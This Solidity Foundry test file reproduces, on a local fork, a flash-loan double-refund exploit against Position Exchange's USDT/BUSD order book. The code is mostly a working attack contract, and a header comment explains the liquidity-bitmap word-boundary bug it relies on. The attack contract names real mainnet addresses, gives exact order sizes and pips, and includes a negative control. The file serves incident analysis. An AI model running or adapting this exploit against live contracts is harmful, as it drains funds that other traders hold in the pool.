// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import {Test} from "forge-std/Test.sol";

// Position Exchange order-book double-refund PoC (BNB Chain, 2026-12-16). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive.
// Every protocol call is a typed call on the real verified BSC contracts in the snapshot: the
// Lista Moolah flash loan, the PancakeSwap V2 router, the SpotHouse order-book entry point and
// its USDT/BUSD PairManager. The only cheats are deal()/vm.label in the negative control; the
// exploit path uses no deal.
//
// @KeyInfo - Total Lost : 779.79 BUSD from the USDT/BUSD PairManager (all of its BUSD); the attacker made 701.59 BUSD + 4.83 USDT
// Attacker : https://bscscan.com/address/0x81201f6a455383c3067d6d16c6983b80928824c2
// Attack Contract : https://bscscan.com/address/0xd0de0e5973babe15514fc323e4e41f9a9ff242f6
// Vulnerable Contract : https://bscscan.com/address/0x18da82e287dc9f684e437c55448f2af9eeed29d7
// Attack Tx : https://bscscan.com/tx/0xb3eb91a99caedae2b3291d3706353c0fd11348b9b1192a808bca668311a6e1dc
//
// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0x46b0dd60f66b4ece9458aa7088153928ec6d3327#code (PairManager implementation; LiquidityBitmap.unsetBitsRange, PairManager._internalOpenMarketOrderWithMaxFindingWord)
// SpotHouse (the entry point, holds the orders of each trader) : https://bscscan.com/address/0xfc7272905e92f00e90cf3df0b6f95a25230bd86c
//
// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133556068785717506
//
// Position Exchange's spot order book keeps one bit per price step (pip) that says "this pip has resting orders",
// 256 pips to a word. A taker order that eats several pips does not clear them one by one: the pips it consumes
// whole are cleared afterwards in one call, unsetBitsRange(first pip, last pip). That function shifts both ends by
// one and masks a single word, so when the range runs downwards across a word boundary (first pip = 256 * n, last
// pip = 256 * n - 1) it clears only bit 0 of word n and leaves bit 255 of word n - 1 set. No fill is recorded on
// the orders of a pip consumed whole either, so the order at 256 * n - 1 still reads as unfilled and resting
// although the taker took all of it.
//
// The attacker is on both sides. With the price parked at pip 1,126,401 (word 4,400 starts at 1,126,400):
//   - buy 69.3839 USDT at pip 1,126,399 (the last pip of word 4,399), paying 781.54 BUSD into the PairManager
//   - buy 0.001 USDT at pip 1,126,400 (the first pip of word 4,400)
//   - sell 69.3859 USDT at pip 1,126,398 (0.001 more than the two buys, the rest stays as an ask): it fills both
//     buys and is paid 779.99 BUSD, the 781.55 BUSD of the two buys less the 0.2% fee
//   - cancelAllLimitOrder(): the buy at 1,126,399 is still listed as pending with its full size, so its 781.54 BUSD
//     is refunded as well
// The buy order's BUSD leaves the PairManager twice, and the extra payment is the BUSD the PairManager held for
// other traders (779.79 BUSD before, 0.000024 after). The capital is a 1,200 USDT flash loan from Lista Moolah,
// 800 of it swapped to BUSD on PancakeSwap V2. Every call is public.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

interface ISpotHouse {
    enum Side {
        BUY,
        SELL
    }

    function openLimitOrder(address pairManager, Side side, uint256 quantity, uint128 pip) external payable;
    function cancelLimitOrder(address pairManager, uint64 orderIdx, uint128 pip) external;
    function cancelAllLimitOrder(address pairManager) external;
}

interface IPairManager {
    function hasLiquidity(uint128 pip) external view returns (bool);
    function getPendingOrderDetail(uint128 pip, uint64 orderId)
        external
        view
        returns (bool isFilled, bool isBuy, uint256 size, uint256 partialFilled);
}

contract PositionExchange_exp is Test {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant BUSD = IERC20(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
    address constant PAIR_MANAGER = 0x18da82E287Dc9F684E437c55448F2AF9EEED29d7; // base USDT, quote BUSD

    PositionExchangeAttacker attackContract;

    function setUp() public {
        // The attack is transaction 2 of its block; the two before it leave the result unchanged.
        vm.createSelectFork("http://127.0.0.1:8546", 139_771_335);
        attackContract = new PositionExchangeAttacker();
        vm.label(address(USDT), "USDT");
        vm.label(address(BUSD), "BUSD");
        vm.label(PAIR_MANAGER, "PairManager USDT/BUSD");
        vm.label(0xFC7272905E92f00e90cF3DF0b6F95A25230bd86C, "SpotHouse");
        vm.label(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C, "Moolah");
        vm.label(0x10ED43C718714eb63d5aA57B78B54704E256024E, "PancakeSwap V2 Router");
    }

    function testExploit() public {
        uint256 poolBusd = BUSD.balanceOf(PAIR_MANAGER);

        attackContract.attack();

        uint256 busdProfit = BUSD.balanceOf(address(attackContract));
        uint256 usdtProfit = USDT.balanceOf(address(attackContract));
        emit log_named_decimal_uint("PairManager BUSD before", poolBusd, 18);
        emit log_named_decimal_uint("PairManager BUSD after", BUSD.balanceOf(PAIR_MANAGER), 18);
        emit log_named_decimal_uint("attacker BUSD profit", busdProfit, 18);
        emit log_named_decimal_uint("attacker USDT profit", usdtProfit, 18);
        assertEq(poolBusd, 779_791_553_125_880_659_854);
        assertEq(BUSD.balanceOf(PAIR_MANAGER), 23_528_844_825_800);
        assertEq(busdProfit, 701_589_139_942_358_330_284);
        assertEq(usdtProfit, 4_825_362_856_470_787_636);
    }

    // Negative control: the SAME order-book sequence (clear the asks, park the price above the word
    // boundary, place the two buys across the boundary and the sell that takes them) but WITHOUT the
    // final cancelAllLimitOrder() that refunds the already-filled buy a second time. A plain
    // buy-then-sell round trip only pays the 0.2% order-book fee, so it cannot profit. This isolates
    // the double refund of the filled-but-marked-resting order as the sole source of the gain.
    // Cheat-OK: the working capital is dealt instead of flash-borrowed because the benign path has
    // nothing to repay with.
    function testControl_NoCancelRefundNoProfit() public {
        uint256 capital = 1200 ether;
        deal(address(USDT), address(attackContract), capital);
        attackContract.benign();
        uint256 finalUsdt = USDT.balanceOf(address(attackContract));
        int256 net = int256(finalUsdt) - int256(capital);
        emit log_named_decimal_int("control net USDT (no cancelAllLimitOrder)", net, 18);
        assertLt(net, 0);
    }
}

contract PositionExchangeAttacker {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant BUSD = IERC20(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    ISpotHouse constant SPOT_HOUSE = ISpotHouse(0xFC7272905E92f00e90cF3DF0b6F95A25230bd86C);
    address constant PAIR_MANAGER = 0x18da82E287Dc9F684E437c55448F2AF9EEED29d7;

    uint256 constant LOAN = 1200 ether;
    uint256 constant TO_BUSD = 800 ether;

    // Word 4,400 of the liquidity bitmap starts at this pip. One pip is 0.00001 BUSD per USDT.
    uint128 constant BOUNDARY_PIP = 4400 * 256;

    uint256 constant ASKS_BELOW = 185_092_113_104_240_167; // the attack's size for buying the asks below pip 100,100
    uint256 constant BUY_SIZE = 69_383_931_208_805_339_180; // the attack's size: PairManager's BUSD / (11.26399 * 0.998)
    uint256 constant SMALL_BUY = 0.001 ether;

    constructor() {
        USDT.approve(address(MOOLAH), type(uint256).max);
        USDT.approve(address(ROUTER), type(uint256).max);
        BUSD.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(SPOT_HOUSE), type(uint256).max);
        BUSD.approve(address(SPOT_HOUSE), type(uint256).max);
    }

    function attack() external {
        MOOLAH.flashLoan(address(USDT), LOAN, "");
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        swap(address(USDT), address(BUSD), TO_BUSD);

        _placeOrders();

        // The sell took both buys, but only the bit of the pip at the boundary was cleared: the buy
        // below it (order 1 of its pip) still reads as resting and unfilled.
        IPairManager pm = IPairManager(PAIR_MANAGER);
        (bool isFilled,, uint256 size, uint256 partialFilled) = pm.getPendingOrderDetail(BOUNDARY_PIP - 1, 1);
        require(!pm.hasLiquidity(BOUNDARY_PIP) && pm.hasLiquidity(BOUNDARY_PIP - 1), "bitmap");
        require(!isFilled && size == BUY_SIZE && partialFilled == 0, "filled buy should read as pending");

        // So cancelling pays its BUSD out a second time.
        SPOT_HOUSE.cancelAllLimitOrder(PAIR_MANAGER);

        // Swap enough BUSD back to repay the loan (the shortfall plus 0.5%, as the attack did).
        swap(address(BUSD), address(USDT), (LOAN - USDT.balanceOf(address(this))) * 1005 / 1000);
    }

    // Benign variant used by the negative control: the identical order-book sequence, funded by a
    // dealt balance instead of a flash loan, WITHOUT the cancelAllLimitOrder() double refund.
    function benign() external {
        swap(address(USDT), address(BUSD), TO_BUSD);
        _placeOrders();
        // No cancelAllLimitOrder(): the filled buy is not refunded a second time.
        swap(address(BUSD), address(USDT), BUSD.balanceOf(address(this)));
    }

    // The order-book setup shared by the exploit and the control.
    function _placeOrders() internal {
        // 1. Clear the asks. The PairManager cannot pay out the 0.185 USDT its resting asks offer, so park
        //    1 USDT in it with an own ask, buy the asks below, send the USDT received back, and take the 1 USDT out again.
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.SELL, 1 ether, 100_100);
        uint256 usdt = USDT.balanceOf(address(this));
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.BUY, ASKS_BELOW, 100_099);
        USDT.transfer(PAIR_MANAGER, USDT.balanceOf(address(this)) - usdt);
        SPOT_HOUSE.cancelLimitOrder(PAIR_MANAGER, 0, 100_100);

        // 2. With no ask left, a 1 wei buy one pip above the word boundary makes that pip the current price.
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.BUY, 1, BOUNDARY_PIP + 1);
        SPOT_HOUSE.cancelLimitOrder(PAIR_MANAGER, 1, BOUNDARY_PIP + 1);

        // 3. Two buys on either side of the boundary, then one sell that takes both.
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.BUY, BUY_SIZE, BOUNDARY_PIP - 1);
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.BUY, SMALL_BUY, BOUNDARY_PIP);
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.SELL, BUY_SIZE + 2 * SMALL_BUY, BOUNDARY_PIP - 2);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokens(amount, 0, path, address(this), block.timestamp);
    }
}
